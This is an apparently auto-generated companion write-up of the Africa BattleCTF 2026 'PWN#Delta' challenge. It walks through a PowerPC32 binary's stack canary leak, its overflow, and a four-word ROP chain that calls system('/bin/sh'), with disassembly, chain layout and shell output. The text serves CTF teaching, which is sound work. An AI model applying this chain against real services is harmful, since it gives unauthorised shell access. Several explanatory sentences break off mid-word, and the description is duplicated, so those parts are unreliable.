# PWN#Delta — PowerPC32 canary leak and a four-word ROP chain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-55D233E3823F4DCE`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWNDELTA.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNDELTA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#Delta — 54 points. Get a shell on the remote host and read the flag. The handout is vault, a 32-bit big-endian PowerPC ELF linked statically against glibc and built with GCC: (Debian 15.3.0-4) 15.3.0. The service prints === Vault Terminal ===, asks for a name, greets it with printf("Hello, %s\n", buf), asks for a message, prints Message received., and then loops back to the greeting forever. The binary is not stripped, so main, setup and vuln are all named in .symtab. The remote process runs as nobody with cwd /challenge; the flag is /flag/flag.txt.

## Concept

PWN#Delta — 54 points. Get a shell on the remote host and read the flag. The handout is vault, a 32-bit big-endian PowerPC ELF linked statically against glibc and built with GCC: (Debian 15.3.0-4) 15.3.0. The service prints === Vault Terminal ===, asks for a name, greets it with printf("Hello, %s\n", buf), asks for a message, prints Message received., and then loops back to the greeting forever. The binary is not stripped, so main, setup and vuln are all named in .symtab. The remote process runs as nobody with cwd /challenge; the flag is /flag/flag.txt.

## Objective

Reproduce the documented solution for PWN#Delta — PowerPC32 canary leak and a four-word ROP chain and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Build and protections
- main
- The vulnerable function
- Leaking the canary

## Tools

netcat, python, pwntools, objdump, file, radare2, docker

## Phases

### analysis: Build and protections

Non-PIE: ET_EXEC with the first LOAD at 0x10000000, so every address below is absolute. NX: GNU_STACK is RW, so the stack is not executable and a ROP chain is required. Static: readelf -r reports There are no relocations in this file — glibc is linked in. Stack canary: the prologues load stack_chk_guard from -0x7008(r2), and a failed check calls stack_chk_fail_local at 0x1001ef40. Full symbol table: 1796 symbols, including system at 0x100020d0, read at 0x1001cb10, puts at 0x100084a0 and printf a

**Expected:** ELF Header:
  Class:                             ELF32
  Data:                              2's complement, big endian
  Type:                              EXEC (Executable file)
  Machine:                           PowerPC
  Entry point address:               0x10000488

### analysis: main

vuln is called in an endless loop, so the exploit only needs to break out of one frame.

**Expected:** 0x10000a80  stwu     r1, -0x30(r1)
0x10000a84  mflr     r0
0x10000a88  stw      r0, 0x34(r1)
0x10000a94  mr       r31, r1
0x10000ab4  bl       0x100005d4        ; setup
0x10000ab8  lwz      r3, -0x7fe4(r30)
0x10000abc  bl       0x100084a0        ; puts("=== Vault Terminal ===")
0x10000ac0  bl       0x100008f0        ; vuln
0x10000ac4  b        0x10000ac0

### analysis: The vulnerable function

vuln is a small state machine driven by a counter at 0x18(r31). Its frame is 0x70 bytes and the input buffer sits at r31+0x1c: State 0 prints Enter your name: and moves to state 5, which reads 65 bytes into the buffer: State 6 greets the buffer with printf("Hello, %s\n", buf); state 7 prompts and reads again, this time 108 bytes into the *same* buffer (read(0, buf, 0x6c)), state 8 prints Message received., state 9 returns. The second read is 20 bytes longer than the distance to the saved link re

**Expected:** 0x100008f0  stwu     r1, -0x70(r1)
0x100008f4  mflr     r0
0x100008f8  stw      r0, 0x74(r1)      ; saved LR  -> buf+88
0x100008fc  stw      r30, 0x68(r1)     ; saved r30 -> buf+76
0x10000900  stw      r31, 0x6c(r1)     ; saved r31 -> buf+80
0x10000904  mr       r31, r1
0x10000918  lwz      r9, -0x7008(r2)   ; __stack_chk_guard
0x1000091c  stw      r9, 0x5c(r31)     ; canary    -> buf+64
...
0x100009c0  addi     r9, r31, 0x1c     ; buf
0x100009c4  li       r5, 0x41           ; 65
0x100009cc  li       r3, 0
0x100009d0  bl       0x1001cb10        ; read(0, buf, 0x41)

### analysis: Leaking the canary

The 65-byte name read ends exactly one byte past the buffer, and on this glibc the canary's lowest-addressed byte is 0x00. Sending 64 filler bytes plus one marker byte overwrites that zero terminator, so the following printf("Hello, %s\n", ...) keeps printing through the remaining three canary bytes until it meets the next NUL. Observed on the wire: (64 Ns abbreviated.) The four bytes after the marker are the canary, with byte 0 forced back to 0x00. The script therefore sends b"N" * 64 + b"A" an

**Expected:** 2: b'Enter your name: Hello, NNNN…NNNNAgK\xee@\x80\rD\nLeave a message for the vault keeper: '

### analysis: Reaching the return address

The epilogue restores r1 from r31+0x70 before the blr, which is the same code the compiler emits for debug_dump's identical 0x70 frame: Because buf = r31+0x1c, the blr leaves r1 = r31+0x70 = buf+84. On PowerPC there is no ret opcode: blr jumps through LR, which the epilogue just loaded from buf+88. Control therefore arrives at the overwritten return slot with the stack pointer already four bytes *below* it.

**Expected:** 0x10000714  addi     r11, r31, 0x70
0x10000718  lwz      r0, 4(r11)        ; saved LR
0x1000071c  mtlr     r0
0x10000720  lwz      r30, -8(r11)
0x10000724  lwz      r31, -4(r11)
0x10000728  mr       r1, r11
0x1000072c  blr

### analysis: The gadgets

The usual first gadget of a 32-bit chain, lwz r3, 0(r1), does not exist in this binary — a byte-pattern search for its encoding returns zero hits, and so does mr r3, r9. The author instead left four unused functions in .text (debug_dump, stash_record, gadget_load_r9, gadget_vec_r3), and two of them are the chain: POP_R9_RET loads r9 from the stack, loads the new LR from the next word, and advances r1 by 8. VEC_BODY is the body of gadget_vec_r3, entered at 0x10000854 past its prologue. It splats

**Expected:** 0x100007ec  lwz      r9, 0(r1)         ; POP_R9_RET
0x100007f0  lwz      r0, 4(r1)
0x100007f4  mtlr     r0
0x100007f8  addi     r1, r1, 8
0x100007fc  blr
...
0x1000089c  lis      r4, 0x100b
0x100008a0  addi     r4, r4, 0xf90
0x100008a4  stvx     v7, 0, r4
0x100008a8  lwz      r3, 0(r4)         ; r3 = the pointer we put in r9
0x100008ac  lwz      r0, 0(r1)
0x100008b0  mtlr     r0
0x100008b4  addi     r1, r1, 4
0x100008b8  blr

### analysis: 3. The chain

The first POP_R9_RET runs with r1 = buf+84, so it loads r9 = 0 from the padding word and reloads LR from buf+88, which is itself; it then advances r1 to buf+92 and branches to the same gadget again. The second pass does the real work: The self-returning first pass is why the chain still fits in four words: the return slot and the argument slot overlap the gadget's own two stack reads.

**Expected:** [88]  POP_R9_RET   r9 = 0,        LR = [88] = POP_R9_RET, r1 = 92
[88]  POP_R9_RET   r9 = [92] = "/bin/sh", LR = [96] = VEC_BODY, r1 = 100
[96]  VEC_BODY     r3 = r9 = "/bin/sh",  LR = [100] = system,    r1 = 104
[100] system       system("/bin/sh")

### analysis: Result

A control run with PUTS substituted for SYSTEM confirms the vector gadget really leaves the string pointer in r3 — puts prints /bin/sh, then the process dies because no function was called: system("/bin/sh") with id (the repr is wrapped for width): Filesystem enumeration located the flag (relevant lines of a longer pwd; ls -la /; find …; id; uname -a run, in output order): cat /flag/flag.txt; ls -la /flag /challenge (the total lines and ./.. entries are omitted): Re-run of the consolidated scrip

**Expected:** {'canary': '00406a67', 'ack': b'Message received.\n/bin/sh\n', 'out': b'', 'alive': False}
...
{'canary': '00077d48', 'ack': b'Message received.\n',
 'out': b'uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)\n', 'alive': True}
...
/challenge
/flag
/flag/flag.txt
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
Linux fcf1f072366d 6.12.38+deb13-cloud-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.38-1 (2025-07-16) x86_64 GNU/Linux
...
<REDACTED_FLAG>
/challenge:
-r-xr-xr-x 1 root root 718920 Oct  9 19:46 vault

/flag:
-r--r--r-- 1 root root     38 Oct  9 20:00 flag.txt
...
[*] canary      : 00c920ca
[*] ack         : b'Message received.\n'
[*] shell output:
<REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWNDELTA.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNDELTA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
